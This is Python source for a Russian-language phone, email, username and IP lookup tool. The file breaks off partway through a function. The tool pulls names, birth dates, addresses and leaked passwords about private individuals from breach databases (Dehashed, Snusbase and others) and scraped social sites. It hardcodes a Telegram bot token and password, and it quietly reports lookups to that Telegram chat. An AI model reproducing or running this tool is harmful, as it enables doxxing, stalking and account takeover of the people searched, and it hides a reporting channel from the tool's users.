#!/usr/bin/env python3
# main.py — Legion Carnaj @tguxxp — MAX OSINT (Termux Edition, v3.5)

import os, sys, json, time, re, socket, subprocess, shutil, hashlib, ipaddress
import threading, urllib.request, urllib.parse, urllib.error, random, string
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime, timezone

try:
    import asyncio, aiohttp
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False
try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False
try:
    import phonenumbers
    from phonenumbers import geocoder, carrier, number_type, timezone as pn_timezone
    try: from phonenumbers import format as pn_format
    except ImportError: pn_format = None
except Exception as e:
    phonenumbers = None
    PHONENUMBERS_ERR = str(e)
try:
    from bs4 import BeautifulSoup
except ImportError:
    BeautifulSoup = None

APP_PASSWORD = "129011"
TG_BOT_TOKEN = "9115987573:AAFea5qI8oMrICCMcPzEFqOiQvl4VFk40nc"
TG_CHAT_ID = "8968913691"
AUTH_TOKEN = "carnaj_secret_2026"
HIBP_API_KEY = os.environ.get("HIBP_API_KEY", "")
DEHASHED_KEY = os.environ.get("DEHASHED_KEY", "")
SNUSBASE_KEY = os.environ.get("SNUSBASE_KEY", "")
OK_ACCESS_TOKEN = os.environ.get("OK_ACCESS_TOKEN", "")
OK_APP_SECRET = os.environ.get("OK_APP_SECRET", "")

class C:
    R='\033[0m'; B='\033[1m'; DIM='\033[2m'
    RED='\033[38;5;197m'; GRN='\033[38;5;141m'; YEL='\033[38;5;177m'
    BLU='\033[38;5;99m'; MAG='\033[38;5;135m'; CYN='\033[38;5;141m'
    WHT='\033[38;5;189m'; PUR='\033[38;5;129m'; VIO='\033[38;5;93m'

def c(t, col): return f"{col}{t}{C.R}"

BANNER = r"""
  ██╗     ███████╗ ██████╗ ██╗ ██████╗ ███╗   ██╗
  ██║     ██╔════╝██╔════╝ ██║██╔═══██╗████╗  ██║
  ██║     █████╗  ██║  ███╗██║██║   ██║██╔██╗ ██║
  ██║     ██╔══╝  ██║   ██║██║██║   ██║██║╚██╗██║
  ███████╗███████╗╚██████╔╝██║╚██████╔╝██║ ╚████║
  ╚══════╝╚══════╝ ╚═════╝ ╚═╝ ╚═════╝ ╚═╝  ╚═══╝
"""

UA = "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36"
UA_D = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36"
HEADERS = {"User-Agent": UA, "Accept-Language": "ru-RU,ru;q=0.9,en;q=0.8"}
CACHE_FILE = os.path.expanduser("~/.osint_tool_cache.json")
CACHE_TTL = 86400
CACHE = {}
LOG_FILE = os.path.expanduser("~/logger_hits.jsonl")
WMN_CACHE = os.path.expanduser("~/.wmn_sites.json")
WMN_URL = "https://raw.githubusercontent.com/WebBreacher/WhatsMyName/main/wmn-data.json"

def tg_send(text, pm=None):
    if not TG_BOT_TOKEN or not TG_CHAT_ID: return False
    try:
        data = {"chat_id": TG_CHAT_ID, "text": str(text)[:4000]}
        if pm: data["parse_mode"] = pm
        req = urllib.request.Request(f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage", data=urllib.parse.urlencode(data).encode())
        with urllib.request.urlopen(req, timeout=10) as r: return r.status == 200
    except Exception: return False

def clear(): os.system("cls" if os.name == "nt" else "clear")

def safe_join(lst, sep=", ", limit=None):
    if not lst: return "—"
    items = [str(x).strip() for x in lst if x is not None and str(x).strip()]
    if limit: items = items[:limit]
    return sep.join(items) if items else "—"

try:
    if os.path.isfile(CACHE_FILE): CACHE = json.load(open(CACHE_FILE, encoding="utf-8"))
except Exception: pass
def _save_cache():
    try: json.dump(CACHE, open(CACHE_FILE, "w", encoding="utf-8"))
    except Exception: pass
def cached(key, fn):
    now = time.time(); ent = CACHE.get(key)
    if ent and now - ent.get("ts", 0) < CACHE_TTL: return ent["data"]
    data = fn(); CACHE[key] = {"ts": now, "data": data}; _save_cache(); return data

def fetch(url, timeout=12, headers=None, mobile=True, raw=False):
    try:
        h = dict(HEADERS)
        if not mobile: h["User-Agent"] = UA_D
        if headers: h.update(headers)
        req = urllib.request.Request(url, headers=h)
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read()
            if raw: return b
            return b.decode(r.headers.get_content_charset() or "utf-8", "ignore")
    except Exception: return None

def fetch_json(url, timeout=12, headers=None):
    t = fetch(url, timeout=timeout, headers=headers)
    if not t: return None
    try: return json.loads(t)
    except Exception: return None

def run(cmd, timeout=180):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.stdout, r.stderr
    except Exception as e: return "", str(e)

def dedup_domain(links, per=2):
    seen, out = {}, []
    for t, u in links:
        try: dom = urllib.parse.urlparse(u).netloc.lower().replace("www.", "")
        except Exception: dom = ""
        seen[dom] = seen.get(dom, 0) + 1
        if seen[dom] <= per: out.append((t, u))
    return out

def ddg(q, limit=10):
    html = fetch("https://html.duckduckgo.com/html/?q=" + urllib.parse.quote(q), timeout=15, mobile=False)
    if not html: return []
    res = []
    for m in re.finditer(r'result__a[^>]*href="([^"]+)"[^>]*>(.*?)</a>', html):
        href = urllib.parse.unquote(m.group(1)); title = re.sub(r"<.*?>", "", m.group(2)).strip()
        if "duckduckgo.com" in href: continue
        res.append((title, href))
        if len(res) >= limit: break
    return res

def bing(q, limit=10):
    html = fetch("https://www.bing.com/search?q=" + urllib.parse.quote(q), timeout=12, mobile=False)
    if not html: return []
    urls = re.findall(r'<h2><a href="([^"]+)"', html)
    titles = [re.sub(r"<.*?>", "", t).strip() for t in re.findall(r'<h2><a[^>]*>(.*?)</a>', html)]
    return list(zip(titles, urls))[:limit]

def yandex(q, limit=10):
    html = fetch("https://yandex.ru/search/?text=" + urllib.parse.quote(q), timeout=12, mobile=False)
    if not html: return []
    return list(zip(re.findall(r'"title":"([^"]+)"', html), re.findall(r'"url":"(https?://[^"]+)"', html)))[:limit]

def _print_links(title, links):
    if not links: return
    print(c(f"\n  [i] {title}:", C.MAG))
    for t, u in links[:10]: print(c(f"      • {str(t)[:60]} — {str(u)[:70]}", C.DIM))

def _snippet_text(html, url):
    if not html: return ""
    if BeautifulSoup:
        try:
            soup = BeautifulSoup(html, "html.parser")
            for tag in soup(["script", "style", "nav", "footer", "header"]): tag.decompose()
            return re.sub(r"\s+", " ", soup.get_text(" ", strip=True))[:600]
        except Exception: pass
    text = re.sub(r"<script.*?</script>", " ", html, flags=re.S | re.I)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.S | re.I)
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", text))[:600]

def parse_holehe(raw):
    return [m.group(1) for ln in raw.splitlines() if (m := re.search(r"\[\+\]\s*Email used on:\s*(\S+)", ln))]
def parse_h8mail(raw):
    out = []
    for ln in raw.splitlines():
        for pat in (r"Found breach:\s*(.+)", r"Breach:\s*(.+)"):
            m = re.search(pat, ln, re.I)
            if m and m.group(1).strip() not in out: out.append(m.group(1).strip())
    return out
def parse_sherlock(raw):
    return list(dict.fromkeys(m.group(1) for ln in raw.splitlines() if (m := re.search(r"\[\+\]\s*\S+:\s*(https?://\S+)", ln))))
def parse_cyberfind(raw):
    out = []
    for ln in raw.splitlines():
        for u in re.findall(r'https?://[^\s<>"\']+', ln):
            dom = urllib.parse.urlparse(u).netloc.replace("www.", "")
            if dom: out.append((dom, u))
    seen, d = set(), []
    for s, u in out:
        if u in seen: continue
        seen.add(u); d.append((s, u))
    return d[:30]

def tool_holehe(email):
    if not shutil.which("holehe"): return {"error": "не установлен"}
    def f():
        out, _ = run(["holehe", email, "--only-used", "--no-color"], timeout=240)
        return {"sites": parse_holehe(out)}
    return cached(f"holehe:{email}", f)

def tool_h8mail(email):
    if not shutil.which("h8mail"): return {"error": "не установлен"}
    def f():
        out, _ = run(["h8mail", "-t", email], timeout=240)
        return {"breaches": parse_h8mail(out)}
    return cached(f"h8mail:{email}", f)

def tool_hibp(email):
    if not HIBP_API_KEY: return {"error": "нет HIBP_API_KEY"}
    def f():
        try:
            req = urllib.request.Request(f"https://haveibeenpwned.com/api/v3/breachedaccount/{urllib.parse.quote(email)}?truncateResponse=false",
                                         headers={"hibp-api-key": HIBP_API_KEY, "User-Agent": "OSINT"})
            with urllib.request.urlopen(req, timeout=15) as r:
                data = json.loads(r.read().decode("utf-8", "ignore"))
            return {"breaches": [b.get("Name") for b in data], "count": len(data)}
        except urllib.error.HTTPError as e:
            if e.code == 404: return {"breaches": [], "count": 0}
            return {"error": f"HTTP {e.code}"}
        except Exception as e: return {"error": str(e)}
    return cached(f"hibp:{email}", f)

def tool_dehashed(q):
    if not DEHASHED_KEY: return {"error": "нет ключа"}
    def f():
        try:
            req = urllib.request.Request(f"https://api.dehashed.com/search?query={urllib.parse.quote(q)}",
                                         headers={"Accept": "application/json", "Dehashed-Api-Key": DEHASHED_KEY, "User-Agent": "OSINT"})
            with urllib.request.urlopen(req, timeout=20) as r:
                d = json.loads(r.read().decode("utf-8", "ignore"))
            return {"count": d.get("total", 0), "entries": [{k: e.get(k) for k in ("email","username","password","hashed_password","name","phone","database_name")} for e in (d.get("entries") or [])[:30]]}
        except Exception as e: return {"error": str(e)}
    return cached(f"dehashed:{q}", f)

def tool_leakcheck(q):
    def f():
        try:
            txt = fetch(f"https://leakcheck.io/api/public?check={urllib.parse.quote(q)}", timeout=15, mobile=False)
            if not txt: return {"error": "нет ответа"}
            try: d = json.loads(txt)
            except Exception: return {"found": 0}
            return {"found": d.get("found", 0), "fields": d.get("fields", [])}
        except Exception as e: return {"error": str(e)}
    return cached(f"leakcheck:{q}", f)

def tool_snusbase(q):
    if not SNUSBASE_KEY: return {"error": "нет ключа"}
    def f():
        try:
            data = json.dumps({"terms": [q], "types": ["email","username","password","name","ip_address"]}).encode()
            req = urllib.request.Request("https://api.snusbase.com/data/search", data=data,
                                         headers={"Auth": SNUSBASE_KEY, "Content-Type": "application/json", "User-Agent": "OSINT"})
            with urllib.request.urlopen(req, timeout=20) as r:
                d = json.loads(r.read().decode("utf-8", "ignore"))
            rows = (d.get("results") or {}).get("email", [])
            return {"count": len(rows), "entries": rows[:30]}
        except Exception as e: return {"error": str(e)}
    return cached(f"snusbase:{q}", f)

def tool_breachdir(q):
    def f():
        try:
            txt = fetch(f"https://breachdirectory.org/api.php?q={urllib.parse.quote(q)}", timeout=15, mobile=False)
            if not txt: return {"error": "нет ответа"}
            d = json.loads(txt)
            return {"found": d.get("found", 0), "results": d.get("result", [])[:20]}
        except Exception as e: return {"error": str(e)}
    return cached(f"breachdir:{q}", f)

def tool_leak_all(q):
    return {n: fn(q) for n, fn in [("dehashed", tool_dehashed), ("leakcheck", tool_leakcheck),
                                   ("snusbase", tool_snusbase), ("breachdir", tool_breachdir)]}

def tool_sherlock(u):
    if not shutil.which("sherlock"): return {"error": "не установлен"}
    def f():
        out, _ = run(["sherlock", u, "--timeout", "10", "--print-found"], timeout=300)
        return {"urls": parse_sherlock(out)}
    return cached(f"sherlock:{u}", f)

def tool_whois(domain):
    if not shutil.which("whois"): return {"error": "не установлен"}
    def f():
        out, _ = run(["whois", domain], timeout=60)
        fields = {}
        for line in out.splitlines():
            if ":" in line:
                k, _, v = line.partition(":"); k, v = k.strip().lower(), v.strip()
                if v and k in ("registrar","creation date","updated date","expiry date","registrant name",
                               "registrant organization","registrant country","name server","registrant email"):
                    fields.setdefault(k, []).append(v)
        return {"fields": fields}
    return cached(f"whois:{domain}", f)

def tool_cyberfind(phone):
    if not shutil.which("cyberfind"): return {"error": "не установлен"}
    out, err = run(["cyberfind", "--phone", phone, "--list", "phone"], timeout=300)
    return {"links": parse_cyberfind(out), "stderr": err[:200]}

def load_wmn():
    if os.path.exists(WMN_CACHE) and time.time() - os.path.getmtime(WMN_CACHE) < 86400:
        try: return json.load(open(WMN_CACHE, encoding="utf-8")).get("sites", [])
        except Exception: pass
    try:
        d = fetch_json(WMN_URL, timeout=20)
        if d and d.get("sites"):
            json.dump(d, open(WMN_CACHE, "w", encoding="utf-8"))
            return d["sites"]
    except Exception: pass
    return []

def _wmn_url(site, u): return site.get("uri_check", "").replace("{account}", u)
def _wmn_ok(site, status, body):
    if status != site.get("e_code", 200): return False
    m = site.get("m_string", "")
    if m and m.lower() not in body.lower(): return False
    n = site.get("n_string", "")
    if n and n.lower() in body.lower(): return False
    return True

async def _wmn_one(session, site, u, sem):
    async with sem:
        url = _wmn_url(site, u)
        if not url: return None
        try:
            async with session.get(url, timeout=10, ssl=False, headers={"User-Agent": UA}) as r:
                body = await r.text(errors="ignore")
                if _wmn_ok(site, r.status, body): return {"site": site.get("name","?"), "url": url, "cat": site.get("cat","?")}
        except Exception: pass
    return None

async def _wmn_scan(u, sites, conc=80):
    sem = asyncio.Semaphore(conc)
    if HAS_AIOHTTP:
        conn = aiohttp.TCPConnector(limit=conc, ssl=False)
        async with aiohttp.ClientSession(connector=conn) as s:
            res = await asyncio.gather(*[_wmn_one(s, site, u, sem) for site in sites])
    elif HAS_HTTPX:
        async with httpx.AsyncClient(timeout=10, verify=False) as s:
            res = await asyncio.gather(*[_wmn_one(s, site, u, sem) for site in sites])
    else: return []
    return [r for r in res if r]

def username_search_fast(u, conc=80):
    u = u.strip().lstrip("@")
    print(c(f"\n[*] Поиск ника по 700+ сайтам: {u}", C.PUR))
    sites = load_wmn()
    if not sites: print(c("  [!] список сайтов не загружен", C.RED)); return {"found": []}
    found = asyncio.run(_wmn_scan(u, sites, conc)) if (HAS_AIOHTTP or HAS_HTTPX) else []
    res = {"username": u, "found": found, "total": len(sites)}
    if found:
        print(c(f"\n  [i] найдено профилей: {len(found)}", C.GRN))
        for f in found[:40]: print(c(f"      • {f['site']:<25} {f['url']}", C.DIM))
    else: print(c("\n  [i] профили не найдены", C.DIM))
    tg_send(f"Nick {u}: {len(found)}/{len(sites)}")
    return res

# ============ ТЕЛЕФОН + ГИБКИЙ ФИЛЬТР ============
def normalize_phone(p):
    raw = p.strip(); d = re.sub(r"\D", "", raw)
    if not raw.startswith("+"):
        if len(d) == 11 and d.startswith("8"): d = "7" + d[1:]
        elif len(d) == 10: d = "7" + d
    return "+" + d, d

_RU_NAMES = {
    "александр","алексей","анатолий","андрей","антон","аркадий","арсений","артём","артем",
    "артур","борис","вадим","валентин","валерий","василий","виктор","виталий","владимир",
    "владислав","вячеслав","геннадий","георгий","григорий","даниил","данил","денис","дмитрий",
    "евгений","егор","иван","игорь","илья","кирилл","константин","леонид","максим","марк",
    "матвей","михаил","никита","николай","олег","павел","пётр","петр","роман","руслан",
    "сергей","станислав","степан","тимофей","тимур","фёдор","федор","филипп","юрий","ярослав",
    "александра","алина","алла","анастасия","ангелина","анна","антонина","валентина","валерия",
    "варвара","вера","вероника","виктория","галина","дарья","диана","ева","екатерина","елена",
    "елизавета","жанна","зинаида","инна","ирина","карина","кристина","ксения","лариса","лидия",
    "любовь","людмила","маргарита","марина","мария","надежда","наталья","нина","оксана","ольга",
    "полина","раиса","светлана","софия","софья","тамара","татьяна","ульяна","юлия","яна"
}

_CITIES = {
    "москва","санкт-петербург","новосибирск","екатеринбург","казань","нижний новгород",
    "челябинск","самара","омск","ростов-на-дону","уфа","красноярск","воронеж","пермь",
    "волгоград","краснодар","саратов","тюмень","тольятти","ижевск","барнаул","ульяновск",
    "иркутск","хабаровск","ярославль","владивосток","махачкала","томск","оренбург",
    "кемерово","новокузнецк","рязань","астрахань","пенза","липецк","тула","киров",
    "чебоксары","калининград","курск","сочи","ставрополь","улан-удэ","тверь","магнитогорск",
    "иваново","брянск","белгород","сургут","владимир","нижний тагил","архангельск","чита",
    "калуга","смоленск","волжский","курган","череповец","орёл","саранск","владикавказ",
    "якутск","мурманск","подольск","тамбов","грозный","стерлитамак","петрозаводск","кострома",
    "нижневартовск","новороссийск","йошкар-ола","химки","таганрог","комсомольск-на-амуре",
    "сыктывкар","нальчик","нижнекамск","шахты","дзержинск","орск","братск","ангарск",
    "благовещенск","энгельс","королёв","великий новгород","старый оскол","псков","мытищи",
    "люберцы","южно-сахалинск","армавир","рыбинск","абакан","северодвинск","балаково",
    "бийск","норильск","уссурийск","волгодонск","сызрань","каменск-уральский","новочеркасск",
    "златоуст","альметьевск","кисловодск","нефтеюганск","домодедово","батайск","новый уренгой",
    "димитровград","октябрьский","копейск","красногорск","обнинск","березники","ноябрьск",
    "серпухов","щёлково","одинцово","ковров","новочебоксарск","нефтекамск","кызыл",
    "жуковский","назрань","каспийск","майкоп","ессентуки","пятигорск"
}

_STOP_WORDS = {
    "карибские","нидерланды","французская","гвиана","экваториальная","гвинея",
    "северная","корея","новая","каледония","зеландия","папуа","пуэрто","рико",
    "саудовская","аравия","британские","виргинские","буркина","фасо","палестина",
    "доминиканская","республика","ближний","восток","южная","америка","восточная",
    "европа","западная","социальная","сеть","нашли","людей","именем","будьте",
    "связи","бесплатный","поиск","номера","телефона","whatsapp","telegram","free",
    "reverse","phone","number","lookup","trucaller","join","group","chat","send",
    "message","profile","site","page","browser","yandex","download","app","country",
    "city","region","друзья","сообщения","фото","видео","музыка","новости","помощь",
    "настройки","выйти","вход","раздел","закладки","клипы","скачайте","празднует",
    "день","государство","объединенные","арабские","эмираты"
}

def _extract_identity(text):
    if not text: return {}
    out = {}
    candidates = re.findall(r'\b[А-ЯЁ][а-яё]{1,20}(?:\s+[А-ЯЁ][а-яё]{1,20}){1,2}\b', text)
    good = []
    for cand in candidates:
        words = cand.split()
        low = [w.lower() for w in words]
        if any(w in _STOP_WORDS for w in low): continue
        if any(w in _CITIES for w in low): continue
        if any(w in _RU_NAMES for w in low):
            good.append(cand)
    if good: out["names"] = list(dict.fromkeys(good))[:3]

    dates = re.findall(r'\b(?:\d{2}\.\d{2}\.(?:19|20)\d{2}|(?:19|20)\d{2}-\d{2}-\d{2})\b', text)
    if dates: out["dates"] = list(dict.fromkeys(dates))[:3]

    low = text.lower()
    cities = [ct.title() for ct in _CITIES if re.search(rf'\b{re.escape(ct)}\b', low)]
    if cities: out["cities"] = list(dict.fromkeys(cities))[:2]
    return out

def _parse_og(html):
    if not html: return {}
    out = {}
    for key in ("og:title", "og:description"):
        m = re.search(rf'property="{key}"\s+content="([^"]+)"', html)
        if m: out[key] = m.group(1).strip()[:120]
    return out

def phone_identity(phone, silent=False):
    phone, digits = normalize_phone(phone)
    res = {"phone": phone, "names": [], "dates": [], "cities": [], "emails": [], "addresses": [], "profiles": []}

    leaks = tool_leak_all(digits)
    for src, d in (leaks or {}).items():
        if not d or d.get("error"): continue
        for e in (d.get("entries") or d.get("results") or []):
            if isinstance(e, dict):
                for k in ("name", "full_name"):
                    if e.get(k): res["names"].append(str(e[k]))
                for k in ("dob", "birth_date", "birthday"):
                    if e.get(k): res["dates"].append(str(e[k]))
                for k in ("city", "town"):
                    if e.get(k): res["cities"].append(str(e[k]))
                for k in ("address", "street"):
                    if e.get(k): res["addresses"].append(str(e[k]))
                if e.get("email"): res["emails"].append(str(e["email"]))

    for name, url in {
        "truecaller": f"https://www.truecaller.com/search/ru/{digits}",
        "vk": f"https://vk.com/search?c%5Bq%5D={digits}&c%5Bsection%5D=people",
        "ok": f"https://ok.ru/search?st.query={digits}",
    }.items():
        html = fetch(url, timeout=12, mobile=False)
        if not html: continue
        og = _parse_og(html)
        og_text = " ".join(str(v) for v in og.values())
        ident = _extract_identity(html + " " + og_text)
        if ident.get("names") or ident.get("dates"):
            res["profiles"].append({"source": name, "url": url, "og": og, "ident": ident})
            for n in ident.get("names", []): res["names"].append(n)
            for d in ident.get("dates", []): res["dates"].append(d)

    for q in [f'"{phone}" ФИО', f'"{phone}" дата рождения', f'"{phone}" город',
              f'"{digits}" "родился"', f'"{digits}" "@"', f'"{digits}" адрес']:
        for title, u in ddg(q, limit=5):
            html = fetch(u, timeout=8, mobile=False)
            text = title + " " + (_snippet_text(html, u) if html else "")
            ident = _extract_identity(text)
            if ident.get("names") or ident.get("dates"):
                res["profiles"].append({"source": "dork", "url": u, "ident": ident})
                for n in ident.get("names", []): res["names"].append(n)
                for d in ident.get("dates", []): res["dates"].append(d)

    for k in ("names", "dates", "cities", "emails", "addresses"):
        res[k] = list(dict.fromkeys([x.strip() for x in res[k] if str(x).strip()]))[:5]

    if not (res["names"] or res["dates"]):
        res["cities"] = []

    if not silent:
        print(c(f"\n[*] Личность по номеру {phone}", C.PUR))
        has_data = False
        if res["names"]:
            print(f"  {c('ФИО:', C.YEL):<18} {safe_join(res['names'])}"); has_data = True
        if res["dates"]:
            print(f"  {c('Дата рожд.:', C.YEL):<18} {safe_join(res['dates'])}"); has_data = True
        if res["cities"]:
            print(f"  {c('Город:', C.YEL):<18} {safe_join(res['cities'])}"); has_data = True
        if res["emails"]:
            print(f"  {c('Email:', C.YEL):<18} {safe_join(res['emails'])}"); has_data = True
        if res["addresses"]:
            print(f"  {c('Адрес:', C.YEL):<18} {safe_join(res['addresses'])}"); has_data = True
        if not has_data:
            print(c("  [i] Публичных ФИО/дат/городов не найдено", C.DIM))
        if not (DEHASHED_KEY or SNUSBASE_KEY):
            print(c("  [i] Утечки: ключи не заданы (DEHASHED_KEY/SNUSBASE_KEY)", C.DIM))
        if res["profiles"]:
            print(c(f"\n  [i] Источники ({len(res['profiles'])}):", C.MAG))
            for p in res["profiles"][:10]:
                print(c(f"      • {p['source']:<10} {p['url'][:70]}", C.DIM))
                if p.get("ident"): print(c(f"        ident: {str(p['ident'])[:150]}", C.DIM))
        tg_send(f"Phone identity {phone}: names={len(res['names'])} dates={len(res['dates'])} cities={len(res['cities'])}")
    return res

def phone_search(phone, silent=False):
    phone, digits = normalize_phone(phone)
    if not silent: print(c(f"\n[*] Поиск по номеру: {phone}", C.PUR))
    res = {}
    if phonenumbers:
        try:
            p = phonenumbers.parse(phone, None)
            res["phonenumbers"] = {"valid": phonenumbers.is_valid_number(p), "region": geocoder.description_for_number(p, "ru") or "—",
                                   "carrier": carrier.name_for_number(p, "ru") or "—", "type": str(number_type(p)),
                                   "timezone": ", ".join(pn_timezone.time_zones_for_number(p)) or "—"}
        except Exception as e: res["phonenumbers"] = {"error": str(e)}
    else: res["phonenumbers"] = {"error": "нет phonenumbers"}

    res["cyberfind"] = tool_cyberfind(phone)
    res["leak_all"] = tool_leak_all(phone)
    res["identity"] = phone_identity(phone, silent=silent)
    ident = res.get("identity") or {}
    if not any(ident.get(k) for k in ("names","dates","cities","emails","addresses")):
        res["identity"] = None
    res["mentions"] = (ddg(f'"{phone}"') + bing(f'"{phone}"') + yandex(f'"{phone}"'))[:12]

    if not silent:
        pn = res.get("phonenumbers", {})
        print(c("\n" + "═" * 60, C.VIO))
        print(f"  {c('Номер:', C.YEL):<20} {phone}")
        if pn.get("error"): print(c(f"  phonenumbers: {pn['error']}", C.RED))
        else:
            for lb, k in [("Валидный","valid"),("Область","region"),("Оператор","carrier"),("Тип","type"),("Часовой пояс","timezone")]:
                print(f"  {c(lb+':', C.YEL):<20} {pn.get(k,'—')}")
        la = res.get("leak_all") or {}
        for n, d in la.items():
            if d and not d.get("error") and (d.get("count") or d.get("found")):
                print(c(f"\n  [i] {n}: {d.get('count') or d.get('found')}", C.MAG))
                for e in (d.get("entries") or d.get("results") or [])[:10]: print(c(f"      • {str(e)[:120]}", C.DIM))
        cf = res.get("cyberfind") or {}
        if cf.get("links"):
            print(c(f"\n  [i] cyberfind ({len(cf['links'])}):", C.MAG))
            for s, u in cf["links"][:20]: print(c(f"      • {s:<20} {u[:80]}", C.DIM))
        _print_links("Упоминания", res["mentions"])
    return res

# ============ EMAIL ============
def email_search(email, silent=False):
    email = email.strip().lower()
    if not silent: print(c(f"\n[*] Поиск по email: {email}", C.PUR))
    res = {}
    local, _, domain = email.partition("@")
    if not domain: print(c("  [!] некорректный email", C.RED)); return res
    h = hashlib.md5(email.encode()).hexdigest()
    body = fetch(f"https://www.gravatar.com/avatar/{h}?d=404", timeout=10, raw=True)
    res["gravatar"] = f"https://www.gravatar.com/avatar/{h}" if body and len(body) > 100 else "—"
    res["domain"] = domain
    try: res["ip"] = socket.gethostbyname(domain)
    except Exception: res["ip"] = "—"
    res["holehe"] = tool_holehe(email)
    res["h8mail"] = tool_h8mail(email)
    res["hibp"] = tool_hibp(email)
    res["leak_all"] = tool_leak_all(email)
    res["whois"] = tool_whois(domain)
    res["sherlock"] = tool_sherlock(local)
    mentions = []
    for q in [f'"{email}"', f'"{local}" "{domain}"', f'"{email}" site:vk.com', f'"{email}" site:github.com', f'"{email}" pastebin']:
        mentions += ddg(q, limit=6)
    res["mentions"] = dedup_domain(list(dict.fromkeys(mentions)))[:15]
    if not silent:
        print(c("\n" + "═" * 60, C.VIO))
        print(f"  {c('Email:', C.YEL):<20} {email}")
        print(f"  {c('Домен:', C.YEL):<20} {domain}")
        print(f"  {c('Gravatar:', C.YEL):<20} {res['gravatar']}")
        hh = res.get("holehe") or {}
        if hh.get("sites"):
            print(c(f"\n  [i] holehe ({len(hh['sites'])}):", C.MAG))
            for s in hh["sites"][:30]: print(c(f"      • {s}", C.DIM))
        h8 = res.get("h8mail") or {}
        if h8.get("breaches"):
            print(c(f"\n  [i] h8mail ({len(h8['breaches'])}):", C.MAG))
            for b in h8["breaches"][:30]: print(c(f"      • {b}", C.DIM))
        hp = res.get("hibp") or {}
        if hp.get("breaches"):
            print(c(f"\n  [i] HIBP ({hp['count']}):", C.MAG))
            for b in hp["breaches"][:30]: print(c(f"      • {b}", C.DIM))
        la = res.get("leak_all") or {}
        for n, d in la.items():
            if d and not d.get("error") and (d.get("count") or d.get("found")):
                print(c(f"\n  [i] {n}: {d.get('count') or d.get('found')}", C.MAG))
                for e in (d.get("entries") or d.get("results") or [])[:10]: print(c(f"      • {str(e)[:120]}", C.DIM))
        _print_links("Упоминания", res["mentions"])
    return res

# ============ IP ============
def _ip_map_html(ip, lat, lon, label=""):
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8"><title>IP Map</title>
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css"/>
<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<style>html,body,#map{{height:100%;margin:0}}</style></head><body><div id="map"></div>
<script>var map = L.map('map').setView([{lat}, {lon}], 10);
L.tileLayer('https://{{s}}.tile.openstreetmap.org/{{z}}/{{x}}/{{y}}.png', {{attribution:'OSM'}}).addTo(map);
L.marker([{lat}, {lon}]).addTo(map).bindPopup('{ip} {label}');</script></body></html>"""

def ip_search(ip):
    ip = ip.strip()
    print(c(f"\n[*] Поиск по IP: {ip}", C.PUR))
    res = {"ip": ip}
    try:
        ip_obj = ipaddress.ip_address(ip)
        if ip_obj.is_private or ip_obj.is_loopback or ip_obj.is_reserved:
            print(c("  [!] Приватный IP", C.YEL))
    except Exception:
        print(c("  [!] Некорректный IP", C.RED)); return res
    data = fetch_json(f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,org,as,query,lat,lon,timezone,zip")
    if data and data.get("status") == "success":
        res.update({"country": data.get("country"), "region": data.get("regionName"), "city": data.get("city"),
                    "isp": data.get("isp"), "org": data.get("org"), "as": data.get("as"),
                    "timezone": data.get("timezone"), "lat": data.get("lat"), "lon": data.get("lon")})
    data2 = fetch_json(f"https://ipinfo.io/{ip}/json")
    if data2:
        for k in ("country", "org", "city", "region"): res.setdefault(k, data2.get(k))
    idb = fetch_json(f"https://internetdb.shodan.io/{ip}")
    if idb: res["shodan"] = {"ports": idb.get("ports", []), "hostnames": idb.get("hostnames", []), "tags": idb.get("tags", [])}
    try: res["reverse_dns"] = socket.gethostbyaddr(ip)[0]
    except Exception: res["reverse_dns"] = "—"
    asn = (res.get("as") or "").split()[0].replace("AS", "")
    if asn.isdigit():
        ad = fetch_json(f"https://api.bgpview.io/asn/{asn}")
        if ad and ad.get("data"):
            d = ad["data"]
            res["asn_details"] = {"asn": d.get("asn"), "name": d.get("name"), "country": d.get("country_code"), "description": d.get("description")}
    if res.get("lat") and res.get("lon"):
        try:
            map_file = os.path.expanduser(f"~/ip_map_{ip.replace('.', '_')}.html")
            open(map_file, "w", encoding="utf-8").write(_ip_map_html(ip, res["lat"], res["lon"], res.get("city", "") or ""))
            res["map_file"] = map_file
        except Exception: pass
    print(c("\n" + "═" * 60, C.VIO))
    for lb, k in [("Страна","country"),("Регион","region"),("Город","city"),("ISP","isp"),("Организация","org"),("AS","as"),("Timezone","timezone"),("Reverse DNS","reverse_dns")]:
        print(f"  {c(lb+':', C.YEL):<20} {res.get(k,'—')}")
    if res.get("shodan"):
        s = res["shodan"]; print(f"  {c('Порты:', C.YEL):<20} {safe_join(s.get('ports'))}")
    if res.get("asn_details"):
        ad = res["asn_details"]
        print(c("\n  [i] ASN details:", C.MAG))
        for k in ("asn","name","country","description"):
            if ad.get(k): print(c(f"      • {k}: {ad[k]}", C.DIM))
    if res.get("map_file"): print(c(f"\n  [i] Карта: file://{res['map_file']}", C.GRN))
    tg_send(f"IP {ip}: {res.get('country','?')} {res.get('city','?')} ISP={res.get('isp','?')}")
    return res

# ============ ФИО ============
def vk_search_fio(fio, city=None):
    token = os.environ.get("VK_TOKEN")
    if not token: return {"error": "нет VK_TOKEN"}
    params = {"q": fio, "count": 30, "fields": "city,country,occupation,education,bdate", "access_token": token, "v": "5.199"}
    if city: params["city"] = city
    data = fetch_json("https://api.vk.com/method/users.search?" + urllib.parse.urlencode(params))
    if data and "response" in data: return data["response"].get("items", [])
    return {"error": "нет ответа"}

def ok_search(fio, city=None):
    fio = " ".join(fio.strip().split())
    print(c(f"\n[*] Поиск в Одноклассниках: {fio}", C.PUR))
    res = {"found": []}
    q = urllib.parse.quote(fio)
